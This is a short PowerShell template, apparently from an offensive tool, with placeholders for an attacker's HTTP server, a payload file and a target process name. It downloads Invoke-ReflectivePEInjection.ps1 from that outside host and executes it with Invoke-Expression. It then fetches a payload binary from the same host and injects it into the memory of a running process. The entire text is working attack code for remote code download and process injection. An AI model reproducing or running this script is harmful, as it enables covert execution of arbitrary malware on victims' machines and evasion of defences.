$bytes = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/Invoke-ReflectivePEInjection.ps1')
$code = [System.Text.Encoding]::UTF8.GetString($bytes)
Invoke-Expression $code
$bytes = (New-Object System.Net.WebClient).DownloadData('http://{http_ip}:{http_port}/{payload_file}')
$process_name = '{process_name}'
$procid = (Get-Process -Name $process_name).Id
Write-Host "Injecting into process ID: $procid of $process_name"
Write-Host "bytes length: $($bytes.Length)"
Invoke-ReflectivePEInjection -PEBytes $bytes -ProcId $procid -Verbose